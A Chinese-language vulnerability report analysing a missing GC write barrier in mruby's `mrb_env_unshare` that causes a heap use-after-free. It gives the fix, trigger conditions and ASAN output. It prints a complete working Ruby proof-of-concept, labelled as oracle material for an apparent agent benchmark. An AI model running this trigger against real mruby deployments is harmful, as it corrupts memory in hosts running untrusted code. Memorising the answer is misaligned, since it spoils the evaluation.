# 漏洞报告：mruby `mrb_env_unshare` 缺失 GC 写屏障 → 悬垂引用 UAF（OSS-Fuzz 57672）

> 撰写日期 2026-10-14。结论基于定点源码阅读 + 本仓已验证 PoC（本仓复现 3/3、当时 harness 复现 6/6）。
> 相关：[`state-gated-bugs-57672-62290.md`](state-gated-bugs-57672-62290.md)、
> [`experiment-records/2026-10-09-mruby-57672-static-report-versions.md`](experiment-records/2026-10-09-mruby-57672-static-report-versions.md)。

## 1. 概要

| 项 | 内容 |
|---|---|
| 标识 | OSS-Fuzz issue **57672**（ARVO 数据集编号 57672；上游修复提交未提 CVE，**未见 CVE 编号**） |
| 项目 | [mruby/mruby](https://github.com/mruby/mruby) —— 轻量级嵌入式 Ruby（VM + 增量 GC） |
| 受影响版本 | commit `2de602b8696bc21e4cbc2c6e08e2fae27b1ad79b`（2023-04-01）。上游 3.2.0 版本（2023-02）**有**该屏障，本 commit 已**丢失**（回归），故受影响区间至少覆盖 2023-04-01 至修复提交 |
| 修复版本 | commit `93648fc954c0133acc6e89860ba49f78ca60460f`（2023-06-02，Matz），标题 *"gc.c (mrb_env_unshare): fix a write barrier bug"*，**1 文件 +1 行** |
| 缺陷类型 | 缺失 GC 写屏障（incremental GC 记录集不完整）→ 悬垂引用被读 → `heap-use-after-free` |
| CWE | CWE-416（Use After Free）；根因亦可归 CWE-787/CWE-665 的边缘，但以 UAF 计 |
| 影响 | 运行特制 Ruby 程序即可触发内存破坏；在"用 mruby 执行不可信代码"的部署里可升级为任意读写（本报告未构造 exploit，按内存破坏计） |
| 攻击面 | 源码文本：`oss-fuzz/mruby_fuzzer.c:14` → `mrb_load_string(mrb, code)`，**输入是一段 Ruby 源码** |
| 触发确定性 | 崩溃**确定**（同一程序必崩），但"状态成立"依赖 GC 时序，需要分配压力把 white 对象扫掉 |
| 已验证 PoC | `results/experiments/mruby-57672-coverage-focus-3600/repro/candidate_001.rb`，554 B，`sha256 ebf4d617407ae2a12cc101b0b800eb98a6f86b9043693a523932df1cff4395f4` |

## 2. 根因

### 2.1 缺失的那一行

帧返回时，被闭包捕获的**栈上**环境会被搬到堆上，`mrb_env_unshare`（`src/vm.c`）负责这次搬迁。
受影响版本（`2de602b8`）的该函数：

```c
  else if (p) {
    stack_copy(p, e->stack, len);     // 把栈帧里的槽拷进新堆缓冲
    e->stack = p;                     // env 现在指向堆缓冲
    MRB_ENV_CLOSE(e);
    return TRUE;                      // ← 这里缺少写屏障
  }
```

上游修复（`93648fc9`）就是在 `MRB_ENV_CLOSE(e);` 之后补一行：

```diff
@@ -395,6 +395,7 @@ mrb_env_unshare(mrb_state *mrb, struct REnv *e, mrb_bool noraise)
     stack_copy(p, e->stack, len);
     e->stack = p;
     MRB_ENV_CLOSE(e);
+    mrb_write_barrier(mrb, (struct RBasic*)e);
     return TRUE;
```

对照：**赋值路径是有屏障的**——`OP_SETUPVAR`（`vm.c:1618-1627`）在写捕获变量后调用
`mrb_write_barrier(mrb, (struct RBasic*)e);`。缺屏障的仅是"搬迁到堆"这条路径。

### 2.2 为什么这会造成 UAF（增量 GC 语义）

mruby 的增量 GC 用颜色分层：**black** = 已扫描完、不会再被扫描的对象；**white** = 未标记、本轮回收。
不变量是"black 不能指向 white"。当黑对象新增对白对象的引用时，必须用写屏障把自己重新拉回
待扫描集合，否则 GC 扫完 black 之后就不再回看它，它引用的白对象会被当成垃圾回收掉。

`mrb_env_unshare` 拷贝的槽里可能装着**刚分配的白对象**（脚本在闭包创建**之后**才给变量赋的值）。
如果 `e` 已经是 black（例如帧还活着时发生过 `GC.start` 把它提升到老年代），这次搬迁就建立了
"black → white"却**没有**屏障：

```
black env e ──stack[0]──► white Array     （屏障缺失，GC 不知情）
        ↓ 下一次 minor GC 扫描
   Array 被判为垃圾 → obj_free → mrb_free(ary->as.heap.ptr)
        ↓
   e->stack[0] 仍指向已释放内存
        ↓
   通过闭包读 x  →  ASAN: heap-use-after-free
```

### 2.3 崩溃形态：读点 ≠ 根因点

同一根因会在**任意**解引用该悬垂对象的读点冒出来。本仓历史观察到的读点包括：

| 读点 | 栈顶 | 说明 |
|---|---|---|
| `array.c:1245` `mrb_ary_entry` ← `mrb_ary_aget` ← `mrb_vm_exec` | `Array#[]` | 已验证 PoC（`Array.new(500,7)`） |
| `string.c:73` `str_init_embed` | 字符串字面量 | 见 `results/experiments/mruby-env-write-barrier/…` |
| `string.c:1685` `mrb_byte_hash_step` | 哈希键 | 同上 |
| `gc.c:436` `mrb_gc_protect` | GC 自身遍历 | 同上 |

因此**"ASAN 栈顶不是 `mrb_env_unshare`"不能否证该候选**——判据应是"释放栈里有没有
`obj_free` + 增量 GC、以及对象是否被黑 env 引用"。

## 3. 触发条件（五条必须同时成立）

已验证 PoC 的注释逐条对上了这五条：

```ruby
def make
  x = nil
  f = -> { x }            # ① 闭包捕获局部变量 → 环境在栈上且被共享
  GC.start                # ② 帧还活着时 GC → env 被提升为 black（老年代）
  x = Array.new(500, 7)   # ③ 之后给该变量赋一个**新（white）对象**
  f
end

def touch(p)
  p.call[0]               # ⑤ 通过闭包再读它 → UAF 读
end

q = make                  # ④ 帧返回 → mrb_env_unshare 搬迁，且不补屏障
k = 0
while k < 5000
  t = "z" * 20            # ⑤ 分配压力 → 触发 minor GC，把 white 对象扫掉
  touch(q)
  k = k + 1
end
```

| # | 条件 | 为什么要 |
|---|---|---|
| ① | 闭包（`->`/`proc`）捕获局部变量 | 只有被捕获的环境才会走 `mrb_env_unshare`（`MRB_ENV_ONSTACK_P`） |
| ② | 环境变 **black** | 同样是 black 才需要屏障；未提升则下轮 GC 会正常扫描栈 |
| ③ | 之后写入**白（新）对象** | 制造"black→white"引用 |
| ④ | 帧返回（搬迁） | 触发缺失屏障的那条路径 |
| ⑤ | 分配压力 + 再读 | 让 GC 真的回收，并让悬垂引用被解引用 |

缺少任意一条都不崩：不调 `GC.start` → 环境未提升；不在捕获后赋值 → 槽里没有新对象；
不返回帧 → 不走 unshare；没有分配循环 → GC 不扫。

## 4. 复现

```sh
# 目标镜像（本仓自带）
docker run --rm -v "$PWD/results/experiments/mruby-57672-coverage-focus-3600/repro:/in:ro" \
  --entrypoint bash local/mruby-arvo-prebuilt-symcc:2de602b-cov1 \
  -lc 'timeout 120s /out/mruby_fuzzer /in/candidate_001.rb; echo EXIT=$?'
# → EXIT=1，ASAN: heap-use-after-free，READ of size 8
#    #0 mrb_ary_entry array.c:1245 ← mrb_ary_aget array.c:974 ← mrb_vm_exec
#    释放栈: obj_free gc.c:817 (MRB_TT_ARRAY) ← incremental_sweep_phase gc.c:1133
```

完整 ASAN 日志：`results/experiments/mruby-57672-coverage-focus-3600/repro/asan-log.txt`
（当时 harness 记录：连续 6 次复现，`dup_check` 记 `input_sha256=ebf4d617…`）。

**同族对照实验**：把 ② `GC.start` 去掉或把 ③ 挪到 `GC.start` 之前，程序不再崩——
可用来验证"门是状态而不是代码路径"。

## 5. 上游修复分析

一行修复，语义精确：

- **为什么只需要一行**：屏障补在"建立 black→white 引用"的那一处即可，GC 会重新扫描该 env，
  进而标记它引用的对象；
- **为什么不是"复活对象"这种 hack**：写屏障是增量 GC 的既有协议（`OP_SETUPVAR` 早在用它），
  unshare 路径只是漏了；
- **修复后行为**：无功能变化，只是多一次"重新入灰"，代价可忽略。

补充：该屏障在 3.2.0（2023-02）存在，在 `2de602b8`（2023-04-01）缺失，在 `93648fc9`（2023-06-02）恢复
——即这是一次**回归**，回归引入者本报告未追溯（ARVO 只钉了脆弱 commit）。

## 6. 影响与可利用性

1. **内存破坏**：UAF 的读/写点由悬垂对象被如何解引用决定；本 PoC 是只读数组元素。若把
   ③ 换成字符串/哈希等对象、并在释放后触发写操作，破坏面会更大。
2. **攻击面取决于宿主**：mruby 是嵌入式解释器，其输入通常是"程序"。若宿主用它执行
   **不可信/半可信 Ruby 代码**（插件系统、规则引擎、云函数等），则该 bug 是真实的 RCE 可能路径；
   若宿主只跑自家代码，则风险降为崩溃。
3. **可检测性差**：崩溃与否取决于 GC 时序；没有分配压力就不会触发。这也是它在 fuzz 里
   "能找到但难"的根本原因（见 `state-gated-bugs-57672-62290.md` §2.3）。

## 7. 检测与防护建议

1. **补丁**：`mrb_env_unshare` 内 `e->stack = p;` 之后加 `mrb_write_barrier(mrb, (struct RBasic*)e);`
   （等价于上游 `93648fc9`）。**注意位置**：必须在 `e->stack = p` 之后、返回之前。
2. **审计同类点**：搜索所有"把对象指针写进某个已存在对象、却没有对应屏障"的位置
   （尤其 `stack_copy` / `memcpy` 批量搬迁路径，它们最容易漏）。
3. **变体构建（强烈建议用于自动化发现）**：在调试/测试构建里加断言——
   "若 e 是 black 且被拷贝的槽里有 white 对象 → 立即 abort"。这样"缺屏障"从
   **偶发 UAF** 变成**确定性信号**，agent/fuzzer 不必再等 GC 时序凑巧。这是把该类 bug
   纳入自动化流水线的最低成本做法。
4. **回归用例**：把 554 B PoC 纳入测试集（崩 → 不崩），并保留一个"去掉 `GC.start` 不崩"的负例。

## 8. 附录：已验证 PoC 全文（oracle 材料，**不得放进 agent 容器**）

```ruby
def make
  x = nil
  f = -> { x }
  GC.start          # promote the on-stack env (e) and the closure to old/black
  x = Array.new(500, 7)  # white object captured by e
  f
end

def touch(p)
  p.call[0]
end

q = make            # returning pops the frame -> mrb_env_unshare copies x into e
                    # without a write barrier; e stays black, x stays white
k = 0
while k < 5000
  t = "z" * 20      # allocations eventually trigger a minor GC; x is swept
  touch(q)          # e->stack[0] still aliases the freed array -> UAF read
  k = k + 1
end
```
